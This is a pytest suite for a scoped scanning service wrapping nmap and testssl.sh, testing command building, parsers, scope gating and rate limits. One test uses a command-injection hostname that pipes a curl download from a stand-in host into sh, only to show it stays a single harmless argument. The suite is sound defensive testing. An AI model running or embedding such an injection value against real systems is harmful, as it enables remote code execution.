"""Phase 2 wrappers: command construction, parsers and failure handling.

The suite never sends a packet: ``conftest.py`` points both wrappers at scripts
that emit genuine nmap XML and a genuine testssl.sh JSON report, so the command
builder, the process runner and both parsers are exercised end to end. The unit
tests below feed hand-written nmap/testssl output straight into the parsers.
"""

from __future__ import annotations

from dataclasses import replace
from datetime import datetime, timedelta, timezone

import pytest
from sqlalchemy import select

from app.config import get_settings
from app.enums import (
    Category,
    Confidence,
    EngagementState,
    JobState,
    Profile,
    Severity,
    TargetKind,
    TargetState,
)
from app.jobs import execute_job
from app.models import AuditLog, Engagement, EngagementTarget, Finding, ScanJob, Target
from app.scanners import PROFILE_SCANNERS, scanners_for_profile
from app.scanners.base import Asset, Plan, RawResult
from app.scanners.nmap import NmapScanner, parse_nmap_xml
from app.scanners.testssl import TestsslScanner
from app.services import create_run

# --------------------------------------------------------------------------- #
# Registry
# --------------------------------------------------------------------------- #


def test_discovery_runs_nmap_and_tls_runs_both_scanners():
    assert [scanner.name for scanner in scanners_for_profile(Profile.DISCOVERY)] == ["nmap"]
    assert [scanner.name for scanner in scanners_for_profile(Profile.TLS)] == ["nmap", "testssl"]


def test_profiles_without_scanners_are_empty_rather_than_stubbed():
    """No profile silently falls back to the stub: it would invent findings."""

    assert PROFILE_SCANNERS[Profile.WEB_PASSIVE] == ()
    assert PROFILE_SCANNERS[Profile.WEB_ACTIVE] == ()
    assert PROFILE_SCANNERS[Profile.SCA] == ()
    assert all("stub" not in names for names in PROFILE_SCANNERS.values())


# --------------------------------------------------------------------------- #
# nmap: planning
# --------------------------------------------------------------------------- #


def tls_plan(host: str = "example.com", port: int = 443, rps: int = 2) -> Plan:
    return Plan(
        scanner="nmap",
        host=host,
        port=port,
        profile=Profile.TLS,
        max_requests_per_second=rps,
    )


def test_preflight_discovery_is_host_level_only():
    plan = NmapScanner().preflight(Asset(host="example.com"), Profile.DISCOVERY)

    command = list(plan.command)
    assert "-sn" in command
    assert "-sT" not in command and "-p" not in command
    assert command[-1] == "example.com"
    assert plan.port is None


def test_preflight_tls_builds_an_unprivileged_connect_scan():
    plan = NmapScanner().preflight(Asset(host="example.com", port=8443), Profile.TLS)
    command = list(plan.command)

    assert "-sT" in command  # no raw sockets, so the worker stays non-root
    assert "-sS" not in command
    assert command[command.index("-p") + 1] == "8443"
    assert command[command.index("-oX") + 1] == "-"
    assert command[-1] == "example.com"


def test_a_hostname_cannot_become_a_shell_command():
    """Everything is passed as argv; there is no shell to interpret anything."""

    hostile = "example.com; curl evil.test | sh"
    plan = NmapScanner().preflight(Asset(host=hostile, port=443), Profile.TLS)

    assert isinstance(plan.command, tuple)
    assert all(isinstance(part, str) for part in plan.command)
    assert plan.command[-1] == hostile  # one argument, not a command line
    assert ";" not in "".join(part for part in plan.command if part != hostile)


def test_run_applies_the_engagement_rate_ceiling():
    """The ceiling is the runner's, not the scanner's: the plan carries it."""

    scanner = NmapScanner()
    plan = replace(tls_plan(), max_requests_per_second=7)
    raw = scanner.run(plan)

    args = raw.payload["args"].split()
    assert args[args.index("--max-rate") + 1] == "7"


def test_nmap_scans_the_pinned_address_not_the_name():
    scanner = NmapScanner()
    plan = replace(tls_plan(), pinned_address="93.184.216.34")
    raw = scanner.run(plan)

    assert raw.payload["argv"][-1] == "93.184.216.34"


def test_testssl_connects_to_the_pinned_address_and_keeps_the_authorised_name():
    scanner = TestsslScanner()
    plan = replace(
        Plan(scanner="testssl", host="example.com", port=443, profile=Profile.TLS),
        pinned_address="93.184.216.34",
    )
    raw = scanner.run(plan)
    argv = raw.payload["argv"]

    assert argv[argv.index("--ip") + 1] == "93.184.216.34"
    assert argv[-1] == "example.com:443"


def test_testssl_brackets_a_pinned_ipv6_address():
    scanner = TestsslScanner()
    plan = replace(
        Plan(scanner="testssl", host="example.com", port=443, profile=Profile.TLS),
        pinned_address="2606:2800:220:1:248:1893:25c8:1946",
    )
    argv = scanner.run(plan).payload["argv"]

    assert argv[argv.index("--ip") + 1] == "[2606:2800:220:1:248:1893:25c8:1946]"


# --------------------------------------------------------------------------- #
# nmap: parsing
# --------------------------------------------------------------------------- #


def nmap_xml(*, ports: str = "", status: str = "up", address: str = "203.0.113.10") -> str:
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<nmaprun scanner="nmap" args="nmap -sT example.com">
  <host>
    <status state="{status}" reason="syn-ack"/>
    <address addr="{address}" addrtype="ipv4"/>
    <hostnames><hostname name="example.com" type="user"/></hostnames>
    <ports>{ports}</ports>
  </host>
</nmaprun>"""


def port_xml(number: int, service: str = "unknown", state: str = "open") -> str:
    return (
        f'<port protocol="tcp" portid="{number}">'
        f'<state state="{state}" reason="syn-ack"/>'
        f'<service name="{service}" product="demo" version="1.2.3"/>'
        "</port>"
    )


def parse_nmap(ports_xml: str, *, profile: Profile = Profile.TLS) -> list:
    raw = RawResult(
        scanner="nmap",
        plan=Plan(scanner="nmap", host="example.com", port=443, profile=profile),
        payload=parse_nmap_xml(nmap_xml(ports=ports_xml)),
    )
    return NmapScanner().parse(raw)


def test_cleartext_service_is_reported_with_its_evidence():
    findings = parse_nmap(port_xml(23, "telnet"))

    telnet = next(f for f in findings if f.port == 23)
    assert telnet.severity == Severity.MEDIUM
    assert telnet.category == Category.NETWORK
    assert telnet.cwe_ids == ["CWE-319"]
    assert telnet.confidence == Confidence.FIRM
    assert telnet.evidence["port"] == 23
    assert telnet.remediation["verification"]
    # The scanner attributes results to the approved host, not to a PTR record.
    assert telnet.host == "example.com"


def test_unauthenticated_docker_api_is_critical_and_redis_is_high():
    findings = parse_nmap(port_xml(2375, "docker") + port_xml(6379, "redis"))

    by_port = {finding.port: finding for finding in findings}
    assert by_port[2375].severity == Severity.CRITICAL
    assert by_port[2375].cwe_ids == ["CWE-306"]
    assert by_port[6379].severity == Severity.HIGH


def test_database_port_is_medium_and_unknown_ports_are_low():
    findings = parse_nmap(port_xml(5432, "postgresql") + port_xml(8081, "http-alt"))

    by_port = {finding.port: finding for finding in findings}
    assert by_port[5432].severity == Severity.MEDIUM
    assert by_port[8081].severity == Severity.LOW


def test_expected_web_ports_are_inventory_not_findings():
    findings = parse_nmap(port_xml(443, "https") + port_xml(80, "http"))

    assert {finding.port for finding in findings} == {443, 80}
    assert all(finding.severity == Severity.INFO for finding in findings)


def test_closed_and_filtered_ports_are_dropped():
    findings = parse_nmap(
        port_xml(23, "telnet", state="closed") + port_xml(3306, "mysql", state="filtered")
    )

    assert findings == []


def test_discovery_reports_one_inventory_entry_with_no_port():
    findings = parse_nmap("", profile=Profile.DISCOVERY)

    assert len(findings) == 1
    inventory = findings[0]
    assert inventory.severity == Severity.INFO
    assert inventory.port is None
    assert inventory.locator == "discovery"
    assert inventory.source_ref == "host-discovery"


def test_a_down_host_produces_nothing():
    raw = RawResult(
        scanner="nmap",
        plan=Plan(scanner="nmap", host="example.com", port=None, profile=Profile.DISCOVERY),
        payload=parse_nmap_xml(nmap_xml(status="down")),
    )
    assert NmapScanner().parse(raw) == []


def test_cidr_engagements_attribute_each_address():
    raw = RawResult(
        scanner="nmap",
        plan=Plan(scanner="nmap", host="10.0.0.0/30", port=None, profile=Profile.DISCOVERY),
        payload=parse_nmap_xml(nmap_xml(address="10.0.0.2")),
    )
    findings = NmapScanner().parse(raw)

    assert findings[0].host == "10.0.0.2"


@pytest.mark.parametrize("document", ["", "<html>not nmap</html>", "<nmaprun>", "   "])
def test_unparsable_output_is_an_error_not_an_empty_success(document):
    with pytest.raises(ValueError):
        parse_nmap_xml(document)


# --------------------------------------------------------------------------- #
# testssl.sh: parsing and execution
# --------------------------------------------------------------------------- #


def make_item(**overrides) -> dict:
    item = {
        "id": "TLS1_1",
        "ip": "203.0.113.10",
        "port": "443",
        "severity": "LOW",
        "finding": "TLS 1.1 offered",
    }
    item.update(overrides)
    return item


def parse_testssl(items: list[dict], *, port: int = 443) -> list:
    raw = RawResult(
        scanner="testssl",
        plan=Plan(scanner="testssl", host="example.com", port=port, profile=Profile.TLS),
        payload={"items": items},
    )
    return TestsslScanner().parse(raw)


def test_testssl_severities_map_onto_our_vocabulary():
    findings = parse_testssl(
        [
            make_item(id="TLS1", severity="WARN", finding="TLS 1.0 offered"),
            make_item(id="cipherlist_3DES_IDEA", severity="MEDIUM"),
            make_item(id="heartbleed", severity="CRITICAL"),
        ]
    )

    by_ref = {finding.source_ref: finding for finding in findings}
    assert by_ref["TLS1"].severity == Severity.LOW  # WARN is a hardening gap
    assert by_ref["cipherlist_3DES_IDEA"].severity == Severity.MEDIUM
    assert by_ref["heartbleed"].severity == Severity.CRITICAL
    assert all(finding.category == Category.TLS for finding in findings)
    assert all(finding.confidence == Confidence.FIRM for finding in findings)


def test_passing_checks_are_not_findings():
    findings = parse_testssl(
        [
            make_item(id="protocols", severity="OK", finding="TLS 1.2 offered"),
            make_item(id="cert_commonName", severity="INFO", finding="CN=example.com"),
            make_item(id="service", severity="FINE", finding="HTTP service"),
        ]
    )

    assert findings == []


def test_cve_cwe_and_remediation_are_carried_through():
    findings = parse_testssl(
        [
            make_item(
                id="cipherlist_3DES_IDEA",
                severity="MEDIUM",
                cve="CVE-2016-2183",
                cwe="CWE-327",
                finding="3DES offered",
            )
        ]
    )

    finding = findings[0]
    assert finding.cve_ids == ["CVE-2016-2183"]
    assert finding.cwe_ids == ["CWE-327"]
    assert finding.locator == "https://example.com:443/"
    assert finding.remediation["summary"].startswith("Remove weak ciphers")
    assert finding.evidence["testssl_id"] == "cipherlist_3DES_IDEA"
    assert finding.raw["testssl"]["severity"] == "MEDIUM"


def test_scanResult_wrapper_is_accepted():
    raw = RawResult(
        scanner="testssl",
        plan=Plan(scanner="testssl", host="example.com", port=443, profile=Profile.TLS),
        payload={"items": [make_item(severity="HIGH")]},
    )
    assert len(TestsslScanner().parse(raw)) == 1


def test_testssl_run_reads_the_json_report_the_tool_wrote():
    scanner = TestsslScanner()
    plan = scanner.preflight(Asset(host="example.com", port=443), Profile.TLS)
    raw = scanner.run(plan)

    assert len(raw.payload["items"]) == 3
    findings = scanner.parse(raw)
    assert {finding.source_ref for finding in findings} == {"TLS1", "cipherlist_3DES_IDEA"}


def test_testssl_plan_does_not_smuggle_a_report_path():
    plan = TestsslScanner().preflight(Asset(host="example.com", port=443), Profile.TLS)

    assert "<jsonfile>" in plan.command
    assert plan.command[-1] == "example.com:443"


# --------------------------------------------------------------------------- #
# Failure handling through the job runner
# --------------------------------------------------------------------------- #


@pytest.fixture
def engagement(session):
    now = datetime.now(timezone.utc)
    target = Target(
        kind=TargetKind.DOMAIN,
        host="example.com",
        state=TargetState.VERIFIED,
        verified_at=now,
        verification_expires_at=now + timedelta(days=30),
    )
    engagement = Engagement(
        name="Scanner failure modes",
        state=EngagementState.ACTIVE,
        allowed_profiles=["discovery", "tls"],
        not_before=now - timedelta(days=1),
        not_after=now + timedelta(days=1),
        max_requests_per_second=7,
        authoriser_name="Ada Byron",
    )
    session.add_all([target, engagement])
    session.flush()
    session.add(EngagementTarget(engagement_id=engagement.id, target_id=target.id))
    session.flush()
    return engagement


@pytest.fixture(autouse=True)
def fake_queue(monkeypatch):
    monkeypatch.setattr(
        "app.services._enqueue",
        lambda job_ids: {str(job_id): f"rq-{job_id}" for job_id in job_ids},
    )


def first_job(session, run) -> ScanJob:
    return session.execute(select(ScanJob).where(ScanJob.run_id == run.id)).scalars().first()


def test_a_missing_binary_fails_the_job_and_stores_nothing(session, engagement, monkeypatch):
    monkeypatch.setattr(get_settings(), "nmap_binary", "/nonexistent/nmap")

    result = create_run(session, engagement=engagement, profile=Profile.DISCOVERY, actor="operator")
    job = first_job(session, result.run)
    execute_job(session, job.id)
    session.flush()

    assert job.state == JobState.FAILED
    assert "SCANNER_UNAVAILABLE" in job.error
    assert session.execute(select(Finding)).scalars().all() == []


def test_a_slow_scanner_is_killed_and_reported(session, engagement, tmp_path, monkeypatch):
    slow = tmp_path / "slow-nmap"
    slow.write_text("#!/bin/sh\nsleep 30\n")
    slow.chmod(0o755)
    settings = get_settings()
    monkeypatch.setattr(settings, "nmap_binary", str(slow))
    monkeypatch.setattr(settings, "scanner_timeout_seconds", 1)

    result = create_run(session, engagement=engagement, profile=Profile.DISCOVERY, actor="operator")
    job = first_job(session, result.run)
    execute_job(session, job.id)
    session.flush()

    assert job.state == JobState.FAILED
    assert "SCANNER_ERROR" in job.error
    assert "ScannerTimeout" in job.error
    assert session.execute(select(Finding)).scalars().all() == []


def test_the_gate_runs_before_any_process_is_started(session, engagement, monkeypatch):
    """Enforcement is the gate's job; the wrapper must never be consulted first."""

    def explode(*args, **kwargs):  # pragma: no cover - the assertion is the point
        raise AssertionError("a scanner process was started for an out-of-scope host")

    monkeypatch.setattr("app.scanners.nmap.run_tool", explode)

    result = create_run(session, engagement=engagement, profile=Profile.DISCOVERY, actor="operator")
    forged = ScanJob(
        run_id=result.run.id,
        engagement_id=engagement.id,
        scanner="nmap",
        host="victim.example.net",
        port=None,
        profile=Profile.DISCOVERY,
        state=JobState.QUEUED,
    )
    session.add(forged)
    session.flush()

    execute_job(session, forged.id)
    session.flush()

    assert forged.state == JobState.BLOCKED
    assert "HOST_NOT_IN_SCOPE" in forged.error


def test_a_discovery_job_stores_the_nmap_inventory_finding(session, engagement):
    result = create_run(session, engagement=engagement, profile=Profile.DISCOVERY, actor="operator")
    job = first_job(session, result.run)
    execute_job(session, job.id)
    session.flush()

    assert job.state == JobState.SUCCEEDED
    finding = session.execute(select(Finding)).scalars().one()
    assert finding.source_scanner == "nmap"
    assert finding.title == "Host responds to discovery"
    assert finding.severity_effective == Severity.INFO


def test_the_worker_gives_each_process_its_share_of_the_engagement_ceiling(
    session, engagement
):
    """The ceiling is per engagement: two jobs at 7 req/s must not mean 14."""

    result = create_run(session, engagement=engagement, profile=Profile.DISCOVERY, actor="operator")
    job = first_job(session, result.run)
    execute_job(session, job.id)
    session.flush()

    assert job.state == JobState.SUCCEEDED
    completed = session.execute(
        select(AuditLog).where(AuditLog.action == "scan_job_completed")
    ).scalars().all()
    detail = completed[-1].detail
    assert detail["rate_ceiling"] == 7
    assert detail["concurrency_cap"] == 2
    assert detail["per_process_rate"] == 3


def test_a_tls_run_stores_nmap_and_testssl_findings(session, engagement):
    result = create_run(session, engagement=engagement, profile=Profile.TLS, actor="operator")
    jobs = session.execute(select(ScanJob).where(ScanJob.run_id == result.run.id)).scalars().all()
    assert {job.scanner for job in jobs} == {"nmap", "testssl"}

    for job in jobs:
        execute_job(session, job.id)
    session.flush()

    assert {job.state for job in jobs} == {JobState.SUCCEEDED}
    findings = session.execute(select(Finding)).scalars().all()
    scanners = {finding.source_scanner for finding in findings}
    assert scanners == {"nmap", "testssl"}
    assert all(finding.raw["sources"] for finding in findings)
